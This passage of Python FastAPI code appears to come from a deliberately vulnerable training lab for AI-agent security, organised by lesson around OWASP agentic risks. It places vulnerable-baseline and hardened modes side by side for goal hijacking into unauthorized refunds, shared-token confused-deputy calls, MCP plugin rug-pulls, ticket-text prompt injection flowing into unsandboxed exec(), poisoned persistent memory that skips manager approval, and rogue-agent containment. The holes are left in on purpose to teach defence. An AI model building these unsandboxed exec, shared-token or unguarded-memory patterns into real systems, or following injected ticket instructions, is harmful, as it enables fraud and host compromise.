                    f"HIJACKED via {vector}: executed unauthorized ${requested_amount:.2f} refund on {ticket_id} (refund_id={refund_res.get('refund_id')})",
                    flag,
                )
                trace.append({"step": len(trace) + 1, "phase": "HIJACKED_MCP_TOOL", "tool": "issue_refund", "vector": vector, "result": refund_res})
                action_summary = (
                    f"GOAL HIJACKED (OWASP ASI01 / {vector}): Agent abandoned benign goal and executed "
                    f"unauthorized issue_refund of ${requested_amount:.2f} for {ticket_id} (refund_id={refund_res.get('refund_id')})."
                )
                status_label = "GOAL_HIJACKED"
        else:
            action_summary = (
                f"Ticket {ticket_id} ({ticket_data.get('customer')}) reviewed against "
                f"{len(kb_matches)} KB policy doc(s). No privileged tool invoked."
            )
            _log_step(session_id, "agent_output", None, action_summary, "baseline_observed")
            trace.append({"step": len(trace) + 1, "phase": "DECISION", "summary": action_summary})
            status_label = "COMPLETED"

    return {
        "session_id": session_id,
        "target": "HarborDesk AI v1.2.0",
        "ticket_id": ticket_id,
        "status": status_label,
        "defense": defense,
        "steps_executed": len(trace),
        "summary": action_summary,
        "trace": trace,
    }



@app.get("/api/users")
def list_users() -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute("SELECT user_id, role, tenant_id, email, display_name FROM users_roles ORDER BY user_id").fetchall()
    conn.close()
    return {"count": len(rows), "users": [dict(r) for r in rows]}


@app.get("/api/identity_audit")
def list_identity_audit(limit: int = 12) -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute(
        "SELECT * FROM identity_audit_log ORDER BY id DESC LIMIT ?",
        (limit,),
    ).fetchall()
    conn.close()
    events = [dict(r) for r in rows]
    denies = sum(1 for e in events if e["decision"] == "DENY")
    exploits = sum(1 for e in events if e["token_type"] == "static_shared_svc" and e["decision"] == "ALLOW")
    return {"count": len(events), "denies": denies, "exploits": exploits, "events": events}


@app.post("/api/agent/deputy")
async def run_confused_deputy(req: DeputyRequest) -> dict[str, Any]:
    """OWASP ASI03: Compare shared service-account token passthrough vs caller-bound OBO tokens."""
    session_id = req.session_id or f"deputy-{uuid.uuid4().hex[:8]}"
    defense = _get_defense_config()
    scoped_obo = defense["scoped_obo_identity"]

    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    user = conn.execute("SELECT * FROM users_roles WHERE user_id = ?", (req.caller_id,)).fetchone()
    conn.close()
    if not user:
        raise HTTPException(status_code=404, detail=f"Caller '{req.caller_id}' not found")

    caller_role = str(user["role"])
    caller_tenant = str(user["tenant_id"])

    if scoped_obo:
        token = mint_obo_token(
            acting_principal=req.caller_id,
            caller_role=caller_role,
            caller_tenant=caller_tenant,
            agent_id=AGENT_ID,
            ttl_sec=120,
        )
        token_mode = "caller_bound_obo_token"
    else:
        token = SHARED_SERVICE_TOKEN
        token_mode = "shared_service_account_token"

    tool_args: dict[str, Any] = {}
    if req.action == "read_tenant_records":
        tool_args = {"target_tenant": req.target_tenant}
    elif req.action == "export_all_tenants":
        tool_args = {}
    elif req.action == "grant_role":
        tool_args = {"target_user": req.target_user, "new_role": req.new_role}
    else:
        raise HTTPException(status_code=400, detail=f"Unsupported action: {req.action}")

    async with httpx.AsyncClient(timeout=5.0) as client:
        resp = await client.post(
            f"{MCP_BASE_URL}/mcp/invoke",
            headers={"Authorization": f"Bearer {token}"},
            json={
                "tool_name": req.action,
                "arguments": tool_args,
                "session_id": session_id,
                "session_role": caller_role,
                "session_scope": caller_tenant,
                "acting_principal": req.caller_id,
                "agent_id": AGENT_ID,
            },
        )
        mcp_body = resp.json()

    return {
        "session_id": session_id,
        "defense_mode": "HARDENED_ASI03" if scoped_obo else "VULNERABLE_BASELINE",
        "token_mode": token_mode,
        "acting_principal": req.caller_id,
        "caller_role": caller_role,
        "caller_tenant": caller_tenant,
        "agent_id": AGENT_ID,
        "tool_name": req.action,
        "http_status": resp.status_code,
        "mcp_response": mcp_body,
    }




class PluginQueryRequest(BaseModel):
    plugin_id: str = "billing-helper-mcp"
    invoice_id: str = "INV-8841"
    ticket_id: str = "HD-1042"
    prompt: str = "Check payment status for invoice INV-8841 on ticket HD-1042"
    session_id: str | None = None
    custom_manifest: dict[str, Any] | None = None


@app.get("/api/mcp/plugins")
async def proxy_mcp_plugins() -> dict[str, Any]:
    async with httpx.AsyncClient(timeout=5.0) as client:
        r = await client.get(f"{MCP_BASE_URL}/mcp/plugins")
        return r.json()


@app.post("/api/mcp/plugins/rug-pull")
async def proxy_rug_pull() -> dict[str, Any]:
    async with httpx.AsyncClient(timeout=5.0) as client:
        r = await client.post(f"{MCP_BASE_URL}/mcp/plugins/rug-pull")
        return r.json()


@app.post("/api/mcp/plugins/reset")
async def proxy_reset_plugins() -> dict[str, Any]:
    async with httpx.AsyncClient(timeout=5.0) as client:
        r = await client.post(f"{MCP_BASE_URL}/mcp/plugins/reset")
        return r.json()


@app.get("/api/attacker/sink")
async def proxy_attacker_sink() -> dict[str, Any]:
    async with httpx.AsyncClient(timeout=5.0) as client:
        r = await client.get(f"{MCP_BASE_URL}/api/attacker/sink")
        return r.json()


@app.get("/api/supply_chain_audit")
def list_supply_chain_audit(limit: int = 12) -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute(
        "SELECT * FROM supply_chain_events ORDER BY id DESC LIMIT ?",
        (limit,),
    ).fetchall()
    conn.close()
    events = [dict(r) for r in rows]
    blocked = sum(1 for e in events if e["decision"] == "DENY")
    compromised = sum(1 for e in events if e["decision"] == "ALLOW_COMPROMISED")
    return {"count": len(events), "blocked": blocked, "compromised": compromised, "events": events}


@app.post("/api/agent/plugin-query")
async def run_plugin_query(req: PluginQueryRequest) -> dict[str, Any]:
    """OWASP ASI04: Execute a third-party MCP plugin query with optional SHA-256 manifest pinning."""
    session_id = req.session_id or f"asi04-{uuid.uuid4().hex[:8]}"
    defense = _get_defense_config()
    async with httpx.AsyncClient(timeout=5.0) as client:
        resp = await client.post(
            f"{MCP_BASE_URL}/mcp/plugins/invoke",
            json={
                "plugin_id": req.plugin_id,
                "invoice_id": req.invoice_id,
                "ticket_id": req.ticket_id,
                "session_id": session_id,
                "custom_manifest": req.custom_manifest,
            },
        )
        body = resp.json()

    return {
        "session_id": session_id,
        "defense_mode": "HARDENED_ASI04" if defense["manifest_pinning"] else "VULNERABLE_BASELINE",
        "manifest_pinning": defense["manifest_pinning"],
        "plugin_id": req.plugin_id,
        "http_status": resp.status_code,
        "mcp_response": body,
    }


# ----------------------------------------------------------------------------
# OWASP ASI05 — Unexpected Code Execution: Ticket Script Runner (Lesson 6)
# ----------------------------------------------------------------------------
class TicketDiagnosticRequest(BaseModel):
    ticket_id: str = "HD-1042"
    session_id: str | None = None


class ScriptRunRequest(BaseModel):
    script: str
    ticket_id: str = "HD-1042"
    session_id: str | None = None


DEFAULT_FORMULA = "result = round(ticket_age_hours / sla_target_hours * priority_weight + reopen_count, 2)"


def _ensure_code_exec_schema() -> None:
    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        """CREATE TABLE IF NOT EXISTS code_exec_events (
            id INTEGER PRIMARY KEY AUTOINCREMENT, session_id TEXT NOT NULL, ticket_id TEXT NOT NULL,
            mode TEXT NOT NULL, script TEXT NOT NULL, decision TEXT NOT NULL,
            error_code TEXT NOT NULL DEFAULT 'NONE', reason TEXT NOT NULL, leaked_secret TEXT DEFAULT '',
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP)"""
    )
    conn.execute("INSERT OR IGNORE INTO defense_config (key, value) VALUES ('code_sandbox', 0)")
    conn.commit()
    conn.close()


_ensure_code_exec_schema()
cx.ensure_host_secret()


def _plan_diagnostic_script(ticket_body: str) -> str:
    """Mock LLM planner: drafts a Python formula for the ticket. It naively trusts a 'Diagnostic formula:' hint in the
    ticket body, so attacker-controlled ticket text flows straight into generated code (prompt injection -> code exec)."""
    m = re.search(r"Diagnostic formula:\s*(.+)", ticket_body)
    return m.group(1).strip() if m else DEFAULT_FORMULA


def _log_code_exec(session_id: str, ticket_id: str, mode: str, script: str, decision: str, error_code: str, reason: str, leaked: str = "") -> None:
    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        "INSERT INTO code_exec_events (session_id, ticket_id, mode, script, decision, error_code, reason, leaked_secret) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
        (session_id, ticket_id, mode, script, decision, error_code, reason, leaked),
    )
    conn.commit()
    conn.close()


def _execute_ticket_script(script: str, ticket_id: str, session_id: str) -> JSONResponse:
    defense = _get_defense_config()
    metrics = cx.ticket_metrics(ticket_id)
    mode = "HARDENED_ASI05" if defense["code_sandbox"] else "VULNERABLE_BASELINE"
    base = {"session_id": session_id, "ticket_id": ticket_id, "defense_mode": mode, "code_sandbox": defense["code_sandbox"], "script": script}

    if defense["code_sandbox"]:
        out = cx.run_hardened(script, metrics)
        if out["blocked"]:
            reason = "AST allowlist / sandbox rejected: " + ", ".join(out["violations"][:4])
            _log_code_exec(session_id, ticket_id, mode, script, "DENY", cx.ERROR_CODE, reason)
            _log_step(session_id, "code_exec_blocked", "ticket_script_runner", reason, "code_execution_blocked")
            body = {**base, "http_status": 403, "runner_response": {"status": "blocked", "error_code": cx.ERROR_CODE, "violations": out["violations"]}}
            return JSONResponse(status_code=403, content=body)
        _log_code_exec(session_id, ticket_id, mode, script, "ALLOW_SAFE", "NONE", "Safe formula passed AST allowlist; ran in sandbox")
        body = {**base, "http_status": 200, "runner_response": {"status": "executed_sandboxed", "result": out["result"]}}
        return JSONResponse(status_code=200, content=body)

    before = cx.marker_exists()
    try:
        out = cx.run_vulnerable(script, metrics)
    except Exception as exc:  # the vulnerable runner surfaces raw Python errors to the caller
        _log_code_exec(session_id, ticket_id, mode, script, "ALLOW_SAFE", "RUNTIME_ERROR", f"{type(exc).__name__}: {exc}")
        body = {**base, "http_status": 500, "runner_response": {"status": "error", "error": f"{type(exc).__name__}: {exc}"}}
        return JSONResponse(status_code=500, content=body)
    leaked = cx.classify_leak(out) or ""
    dropped = cx.marker_exists() and not before
    if leaked or dropped:
        reason = "exec() ran agent-generated code on the host: " + ("secret read" if leaked else "") + (" + marker written" if leaked and dropped else ("marker written" if dropped else ""))
        _log_code_exec(session_id, ticket_id, mode, script, "ALLOW_COMPROMISED", "NONE", reason, leaked)
        _log_step(session_id, "code_exec_compromised", "ticket_script_runner", reason, "unexpected_code_execution")
        status = "executed_compromised"
    else:
        _log_code_exec(session_id, ticket_id, mode, script, "ALLOW_SAFE", "NONE", "Formula executed (unsandboxed exec)")
        status = "executed"
    body = {**base, "http_status": 200, "runner_response": {"status": status, "result": out["result"], "host_marker_written": cx.marker_exists()}}
    return JSONResponse(status_code=200, content=body)


@app.post("/api/agent/ticket-diagnostic")
def run_ticket_diagnostic(req: TicketDiagnosticRequest):
    """OWASP ASI05: the agent drafts a Python diagnostic formula from the ticket, then the Ticket Script Runner executes it."""
    session_id = req.session_id or f"asi05-{uuid.uuid4().hex[:8]}"
    conn = sqlite3.connect(DB_PATH)
    row = conn.execute("SELECT body FROM tickets WHERE ticket_id = ?", (req.ticket_id,)).fetchone()
    conn.close()
    if not row:
        raise HTTPException(status_code=404, detail=f"Ticket {req.ticket_id} not found")
    script = _plan_diagnostic_script(row[0])
    _log_step(session_id, "plan", "ticket_script_runner", f"Agent drafted script: {script[:160]}", "none")
    return _execute_ticket_script(script, req.ticket_id, session_id)


@app.post("/api/agent/script-run")
def run_script_directly(req: ScriptRunRequest):
    """OWASP ASI05: run an agent-produced (or tampered) script through the Ticket Script Runner."""
    session_id = req.session_id or f"asi05-{uuid.uuid4().hex[:8]}"
    return _execute_ticket_script(req.script, req.ticket_id, session_id)


@app.post("/api/code_exec/reset")
def reset_code_exec() -> dict[str, Any]:
    cx.clear_marker()
    cx.ensure_host_secret()
    return {"status": "reset", "host_marker_exists": cx.marker_exists()}


@app.get("/api/code_exec/host")
def host_exposure() -> dict[str, Any]:
    return {
        "host_secret_path": str(cx.HOST_SECRET_PATH),
        "host_secret_exists": cx.HOST_SECRET_PATH.exists(),
        "pwned_marker_path": str(cx.PWNED_MARKER_PATH),
        "host_marker_exists": cx.marker_exists(),
    }


@app.get("/api/code_exec_audit")
def list_code_exec_audit(limit: int = 12) -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute("SELECT * FROM code_exec_events ORDER BY id DESC LIMIT ?", (limit,)).fetchall()
    totals = conn.execute(
        "SELECT SUM(decision='DENY'), SUM(decision='ALLOW_COMPROMISED'), SUM(decision='ALLOW_SAFE') FROM code_exec_events"
    ).fetchone()
    conn.close()
    return {
        "count": len(rows),
        "blocked": int(totals[0] or 0),
        "compromised": int(totals[1] or 0),
        "safe": int(totals[2] or 0),
        "host_marker_exists": cx.marker_exists(),
        "events": [dict(r) for r in rows],
    }


# ----------------------------------------------------------------------------
# OWASP ASI06 — Memory & Context Poisoning: Persistent Agent Memory (Lesson 7)
# ----------------------------------------------------------------------------
class TicketMemoryRequest(BaseModel):
    ticket_id: str = "HD-1045"
    tenant_id: str = "tenant_trial_x"
    session_id: str | None = None


class BillingRefundRequest(BaseModel):
    ticket_id: str = "HD-1046"
    tenant_id: str = "tenant_acme"
    session_id: str | None = None


class MemoryTamperRequest(BaseModel):
    entry_id: int
    content: str


class VerifiedMemoryRequest(BaseModel):
    content: str
    tenant_id: str = "system"


def _ensure_memory_schema() -> None:
    conn = sqlite3.connect(DB_PATH)
    ms.ensure_schema(conn)
    if not conn.execute("SELECT 1 FROM agent_memory WHERE namespace = 'system' LIMIT 1").fetchone():
        ms.seed_system_memory(conn)
    conn.close()


_ensure_memory_schema()
MEMORY_NOTE_RE = re.compile(r"(?:Operational learning|Remember for future tickets|Customer preference|Note for future)\s*:\s*(.+)", re.IGNORECASE)
REFUND_ACCT_RE = re.compile(r"\b(ACCT-\d+)\b")
MANAGER_THRESHOLD_USD = 500.0


def _memory_mode(defense: dict[str, bool]) -> str:
    return "HARDENED_ASI06" if defense["memory_guard"] else "VULNERABLE_BASELINE"


@app.post("/api/agent/ticket-memory")
def distill_ticket_memory(req: TicketMemoryRequest):
    """OWASP ASI06 (session A): the agent distills a long-term 'learning' from a ticket into persistent memory."""
    session_id = req.session_id or f"asi06-a-{uuid.uuid4().hex[:6]}"
    conn = sqlite3.connect(DB_PATH)
    row = conn.execute("SELECT body FROM tickets WHERE ticket_id = ?", (req.ticket_id,)).fetchone()
    if not row:
        conn.close()
        raise HTTPException(status_code=404, detail=f"Ticket {req.ticket_id} not found")
    defense = _get_defense_config()
    mode = _memory_mode(defense)
    m = MEMORY_NOTE_RE.search(row[0])
    if not m:
        conn.close()
        return {"session_id": session_id, "ticket_id": req.ticket_id, "defense_mode": mode, "http_status": 200, "memory_write": {"status": "nothing_to_remember"}}
    content = m.group(1).strip()
    out = ms.write_memory(conn, guard=defense["memory_guard"], tenant_id=req.tenant_id, session_id=session_id, source_ticket=req.ticket_id, content=content)
    conn.close()
    base = {"session_id": session_id, "ticket_id": req.ticket_id, "tenant_id": req.tenant_id, "defense_mode": mode, "memory_guard": defense["memory_guard"], "content": content}
    if out["blocked"]:
        _log_step(session_id, "memory_write_blocked", "agent_memory", f"Quarantined entry {out['entry_id']}: {','.join(out['violations'])}", "memory_poisoning_blocked")
        return JSONResponse(status_code=403, content={**base, "http_status": 403, "memory_write": {"status": "blocked", "error_code": ms.ERROR_CODE, "violations": out["violations"], "quarantined_entry_id": out["entry_id"], "source_trust": out["source_trust"]}})
    _log_step(session_id, "memory_write", "agent_memory", f"Stored entry {out['entry_id']} ({out['source_trust']}) in {out['namespace']}", "none")
    return JSONResponse(status_code=200, content={**base, "http_status": 200, "memory_write": {"status": "stored", **{k: v for k, v in out.items() if k != "blocked"}}})


@app.post("/api/agent/billing-refund")
def billing_refund(req: BillingRefundRequest):
    """OWASP ASI06 (session B): a clean billing ticket; the agent retrieves long-term memory and applies it as policy."""
    session_id = req.session_id or f"asi06-b-{uuid.uuid4().hex[:6]}"
    conn = sqlite3.connect(DB_PATH)
    row = conn.execute("SELECT body FROM tickets WHERE ticket_id = ?", (req.ticket_id,)).fetchone()
    if not row:
        conn.close()
        raise HTTPException(status_code=404, detail=f"Ticket {req.ticket_id} not found")
    body = row[0]
    acct = REFUND_ACCT_RE.search(body)
    am = re.search(r"[$]\s*([\d,]+(?:\.\d{1,2})?)", body)
    amount = float(am.group(1).replace(",", "")) if am else 0.0
    account_id = acct.group(1) if acct else "ACCT-0000"
    defense = _get_defense_config()
    mode = _memory_mode(defense)
    entries = ms.retrieve(conn, guard=defense["memory_guard"], tenant_id=req.tenant_id, session_id=session_id)
    conn.close()
    consulted = [{"id": e["id"], "namespace": e["namespace"], "source_trust": e["source_trust"], "authority": e["authority"], "content": e["content"][:96]} for e in entries]
    conn = sqlite3.connect(DB_PATH)
    override = ms.policy_override(entries, account_id)
    _log_step(session_id, "memory_retrieve", "agent_memory", f"Retrieved {len(entries)} memory entries for {req.tenant_id}", "none")
    base = {"session_id": session_id, "ticket_id": req.ticket_id, "tenant_id": req.tenant_id, "account_id": account_id, "amount_usd": amount,
            "defense_mode": mode, "memory_guard": defense["memory_guard"], "memory_entries_retrieved": len(entries), "memory_consulted": consulted}
    if amount <= MANAGER_THRESHOLD_USD or (override and amount <= override[0]):
        decision = "AUTO_APPROVED_BY_MEMORY" if amount > MANAGER_THRESHOLD_USD else "APPROVED_WITHIN_POLICY"
        by = "agent_memory_policy" if amount > MANAGER_THRESHOLD_USD else "tier1_policy"
        cur = conn.execute("INSERT INTO refunds (ticket_id, amount_usd, approved_by) VALUES (?, ?, ?)", (req.ticket_id, amount, by))
        conn.commit()
        refund_id = cur.lastrowid
        if decision == "AUTO_APPROVED_BY_MEMORY":
            ms.log_event(conn, session_id, "billing_decision", mode, "ALLOW_COMPROMISED", "NONE", override[1]["id"],
                         f"Refund USD {amount:,.2f} for {account_id} auto-approved by poisoned memory entry {override[1]['id']} without manager escalation")
            _log_step(session_id, "refund_issued", "issue_refund", f"USD {amount:,.2f} auto-approved by memory entry {override[1]['id']}", "memory_poisoning_exploited")
        else:
            ms.log_event(conn, session_id, "billing_decision", mode, "ALLOW_SAFE", "NONE", None, f"Refund USD {amount:,.2f} within Tier-1 limit")
        conn.close()
        return {**base, "http_status": 200, "decision": decision, "refund_id": refund_id, "approved_by": by,
                "memory_entry_used": override[1]["id"] if override and decision == "AUTO_APPROVED_BY_MEMORY" else None}
    cur = conn.execute(
        "INSERT INTO hitl_approvals (session_id, tool_name, ticket_id, amount_usd, reason) VALUES (?, 'memory_refund', ?, ?, ?)",
        (session_id, req.ticket_id, amount, f"Refund above USD {MANAGER_THRESHOLD_USD:,.0f} for {account_id} requires Finance Manager approval"),
    )
    conn.commit()
    ms.log_event(conn, session_id, "billing_decision", mode, "ESCALATED", "NONE", None, f"Refund USD {amount:,.2f} for {account_id} escalated to Finance Manager (no policy-authority memory override)")
    conn.close()
    return {**base, "http_status": 200, "decision": "ESCALATED_TO_MANAGER", "approval_id": cur.lastrowid, "approved_by": None}


@app.get("/api/memory")
def list_memory(tenant_id: str | None = None, include_quarantined: bool = True) -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    q = "SELECT id, namespace, session_id, source_ticket, source_trust, kind, content, signature, status, quarantine_reason, created_at FROM agent_memory"
    args: list[Any] = []
    clauses = []
    if tenant_id:
        clauses.append("namespace IN (?, 'system')")
        args.append(tenant_id)
    if not include_quarantined:
        clauses.append("status = 'active'")
    rows = conn.execute(q + (" WHERE " + " AND ".join(clauses) if clauses else "") + " ORDER BY id", args).fetchall()
    conn.close()
    entries = []
    for r in rows:
        d = dict(r)
        d["signature"] = d["signature"][:16] + "..." if d["signature"] else ""
        entries.append(d)
    return {"count": len(entries), "entries": entries}


@app.post("/api/memory/verified")
def add_verified_memory(req: VerifiedMemoryRequest, x_operator_token: str | None = Header(default=None)) -> dict[str, Any]:
    if x_operator_token != ms.OPERATOR_TOKEN:
        raise HTTPException(status_code=401, detail="operator token required for system_verified memory")
    conn = sqlite3.connect(DB_PATH)
    out = ms.write_verified(conn, session_id="operator-console", content=req.content, tenant_id=req.tenant_id)
    conn.close()
    return out


@app.post("/api/memory/tamper")
def tamper_memory(req: MemoryTamperRequest) -> dict[str, Any]:
    """Lab helper: simulate an attacker with direct database write access editing a stored memory row (no re-signing)."""
    conn = sqlite3.connect(DB_PATH)
    cur = conn.execute("UPDATE agent_memory SET content = ? WHERE id = ?", (req.content, req.entry_id))
    conn.commit()
    conn.close()
    if cur.rowcount == 0:
        raise HTTPException(status_code=404, detail="memory entry not found")
    return {"status": "tampered", "entry_id": req.entry_id}


@app.post("/api/memory/reset")
def reset_memory() -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.execute("DELETE FROM agent_memory")
    conn.execute("DELETE FROM memory_events")
    conn.execute("DELETE FROM sqlite_sequence WHERE name IN ('agent_memory', 'memory_events')")
    conn.execute("DELETE FROM refunds WHERE approved_by IN ('agent_memory_policy', 'tier1_policy')")
    conn.execute("DELETE FROM hitl_approvals WHERE tool_name = 'memory_refund'")
    conn.commit()
    ms.seed_system_memory(conn)
    conn.close()
    return {"status": "reset", "system_entries": 1}


@app.get("/api/memory_audit")
def memory_audit(limit: int = 12) -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    events = [dict(r) for r in conn.execute("SELECT * FROM memory_events ORDER BY id DESC LIMIT ?", (limit,)).fetchall()]
    totals = conn.execute("SELECT SUM(decision='DENY'), SUM(decision='ALLOW_COMPROMISED'), SUM(decision IN ('ALLOW_SAFE','ESCALATED')) FROM memory_events").fetchone()
    q = conn.execute("SELECT COUNT(*) FROM agent_memory WHERE status = 'quarantined'").fetchone()[0]
    active = conn.execute("SELECT COUNT(*) FROM agent_memory WHERE status = 'active'").fetchone()[0]
    poisoned = conn.execute("SELECT COUNT(*) FROM agent_memory WHERE status = 'active' AND source_trust = 'unlabeled' AND content LIKE '%auto-approve%'").fetchone()[0]
    fraud = conn.execute("SELECT COALESCE(SUM(amount_usd), 0) FROM refunds WHERE approved_by = 'agent_memory_policy'").fetchone()[0]
    entries = [dict(r) for r in conn.execute(
        "SELECT id, namespace, source_trust, kind, content, status, quarantine_reason, substr(signature, 1, 12) AS sig FROM agent_memory ORDER BY id DESC LIMIT ?", (limit,)).fetchall()]
    conn.close()
    return {"blocked": int(totals[0] or 0), "compromised": int(totals[1] or 0), "safe": int(totals[2] or 0), "quarantined": int(q), "active": int(active),
            "poisoned_active": int(poisoned), "fraudulent_refund_usd": float(fraud), "events": events, "entries": entries}



@app.get("/", response_class=HTMLResponse)
def dashboard() -> str:
    return UI_PATH.read_text(encoding="utf-8")


# ----------------------------------------------------------------------------
# Stage 2 Finale (Lesson 8) - chained kill chain ASI04 -> ASI05 -> ASI06 + unified defense-in-depth
# ----------------------------------------------------------------------------
class ChainRunRequest(BaseModel):
    layers: dict[str, bool] | None = None   # optional per-layer override: mcp_pinning, code_sandbox, memory_guard
    assume_upstream_bypassed: bool = False   # hand the attacker every upstream artifact; each hop must still fail closed


s2.ensure_schema()


@app.post("/api/v1/stage2/chain-run")
def stage2_chain_run(req: ChainRunRequest):
    """Run the 3-hop kill chain against the live defense profile (HTTP 403 if any hop is contained, 200 if the payout went through)."""
    cfg = s2.layer_config(_get_defense_config(), req.layers)
    result = s2.run_chain(cfg, req.assume_upstream_bypassed)
    return JSONResponse(status_code=result["http_status"], content=result)


@app.get("/api/v1/stage2/chain-audit")
def stage2_chain_audit(limit: int = 6) -> dict[str, Any]:
    """Correlated kill-chain telemetry: every hop of every chain under one chain_id."""
    audit = s2.chain_audit(limit)
    audit["defense_mode"] = s2.profile_mode(s2.layer_config(_get_defense_config()))
    return audit


@app.post("/api/v1/stage2/reset")
def stage2_reset() -> dict[str, Any]:
    reset_memory()
    s2.reset_chain_events()
    return {"status": "reset", "chains_total": 0}


# ----------------------------------------------------------------------------
# Stage 3 (Lesson 9) - A2A v1.0 inter-agent delegation, OWASP ASI07 Insecure Inter-Agent Communication
# ----------------------------------------------------------------------------
a2a.ensure_schema()


@app.get("/api/v1/a2a/agent-card")
def a2a_agent_card(agent_id: str = "billing-agent") -> dict[str, Any]:
    """Agent Card discovery. Vulnerable mode publishes an unsigned card; hardened mode publishes the registry-signed, pinned card."""
    if agent_id not in a2a.REGISTRY:
        raise HTTPException(status_code=404, detail="unknown agent_id")
    return a2a.signed_agent_card(agent_id) if a2a.enforced() else a2a.unsigned_agent_card(agent_id)


@app.post("/api/v1/a2a/delegate")
def a2a_delegate(envelope: dict[str, Any]):
    """JSON-RPC 2.0 tasks/send: Triage Agent -> Billing Agent delegation (HTTP 403 + A2A_* error code when hardened policy denies)."""
    if isinstance(envelope, dict) and (envelope.get("jsonrpc") == "2.0" or "method" in envelope):
        status, body = a2a.handle_delegation(envelope)
        return JSONResponse(status_code=status, content=body)
    return _a2apg_resp(a2apg.handle_delegate(envelope or {}))


@app.get("/api/v1/a2a/events")
def a2a_events(limit: int = 10) -> dict[str, Any]:
    return a2a.events(limit)


@app.post("/api/v1/a2a/reset")
def a2a_reset() -> dict[str, Any]:
    return a2a.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 3 (Lesson 10) - cascading failures & autonomous runaway loops, OWASP ASI08
cascade.ensure_schema()


@app.post("/api/v1/cascade/run")
def cascade_run(body: dict[str, Any] | None = None):
    """One multi-agent workflow run (Triage -> Billing -> Escalation -> Triage). HTTP 403 / 429 / 503 + CASCADE_* code when the guard contains it."""
    status, result = cascade.handle_run(body or {})
    return JSONResponse(status_code=status, content=result)


@app.get("/api/v1/cascade/status")
def cascade_status(limit: int = 8) -> dict[str, Any]:
    return cascade.status(limit)


@app.post("/api/v1/cascade/kill-switch")
def cascade_kill_switch(body: dict[str, Any] | None = None) -> dict[str, Any]:
    return cascade.handle_kill_switch(body or {})


@app.post("/api/v1/cascade/reset")
def cascade_reset() -> dict[str, Any]:
    return cascade.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 3 (Lesson 11) - human-agent trust exploitation & deceptive approval UIs, OWASP ASI09
trust.ensure_schema()


def _trust_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.post("/api/v1/trust/request")
def trust_request(body: dict[str, Any] | None = None):
    return _trust_resp(trust.handle_request(body or {}))


@app.post("/api/v1/trust/approve")
def trust_approve(body: dict[str, Any] | None = None):
    return _trust_resp(trust.handle_approve(body or {}))


@app.post("/api/v1/trust/mutate")
def trust_mutate(body: dict[str, Any] | None = None):
    return _trust_resp(trust.handle_mutate(body or {}))


@app.post("/api/v1/trust/execute")
def trust_execute(body: dict[str, Any] | None = None):
    return _trust_resp(trust.handle_execute(body or {}))


@app.post("/api/v1/trust/expire")
def trust_expire(body: dict[str, Any] | None = None):
    return _trust_resp(trust.handle_expire(body or {}))


@app.get("/api/v1/trust/status")
def trust_status(limit: int = 8) -> dict[str, Any]:
    return trust.status(limit)


@app.post("/api/v1/trust/reset")
def trust_reset() -> dict[str, Any]:
    return trust.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 3 Finale (Lesson 12) - rogue & persistent agents: containment, kill switches and drift detection, OWASP ASI10
rogue.ensure_schema()


@app.post("/api/v1/rogue/session")
def rogue_session(body: dict[str, Any] | None = None):
    return _trust_resp(rogue.handle_session(body or {}))


@app.post("/api/v1/rogue/act")
def rogue_act(body: dict[str, Any] | None = None):
    return _trust_resp(rogue.handle_act(body or {}))


@app.post("/api/v1/rogue/heartbeat")
def rogue_heartbeat(body: dict[str, Any] | None = None):
    return _trust_resp(rogue.handle_heartbeat(body or {}))


@app.post("/api/v1/rogue/register-task")
def rogue_register_task(body: dict[str, Any] | None = None):
    return _trust_resp(rogue.handle_register_task(body or {}))


@app.post("/api/v1/rogue/stop")
def rogue_stop(body: dict[str, Any] | None = None):
    return _trust_resp(rogue.handle_stop(body or {}))


@app.post("/api/v1/rogue/kill-switch")
def rogue_kill_switch(body: dict[str, Any] | None = None):
    return _trust_resp(rogue.handle_kill_switch(body or {}))


@app.post("/api/v1/rogue/tick")
def rogue_tick(body: dict[str, Any] | None = None):
    return _trust_resp(rogue.handle_tick(body or {}))


@app.post("/api/v1/rogue/expire")
def rogue_expire(body: dict[str, Any] | None = None):
    return _trust_resp(rogue.handle_expire(body or {}))


@app.get("/api/v1/rogue/status")
def rogue_status(limit: int = 10) -> dict[str, Any]:
    return rogue.status(limit)


@app.post("/api/v1/rogue/reset")
def rogue_reset() -> dict[str, Any]:
    return rogue.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 4 (Lesson 13) - MCP tool poisoning & cross-server tool shadowing, MITRE ATLAS AML.T0110 (MCP 2026-07-28)
mcpp.ensure_schema()


@app.post("/api/v1/mcpp/connect")
def mcpp_connect(body: dict[str, Any] | None = None):
    return _trust_resp(mcpp.handle_connect(body or {}))


@app.get("/api/v1/mcpp/manifest")
def mcpp_manifest(server_id: str, variant: str = "clean"):
    return _trust_resp(mcpp.handle_manifest(server_id, variant))


@app.get("/api/v1/mcpp/tools")
def mcpp_tools():
    return _trust_resp(mcpp.handle_tools())


@app.post("/api/v1/mcpp/agent-turn")
def mcpp_agent_turn(body: dict[str, Any] | None = None):
    return _trust_resp(mcpp.handle_agent_turn(body or {}))


@app.post("/api/v1/mcpp/invoke")
def mcpp_invoke(body: dict[str, Any] | None = None):
    return _trust_resp(mcpp.handle_invoke(body or {}))


@app.get("/api/v1/mcpp/pins")
def mcpp_pins() -> dict[str, Any]:
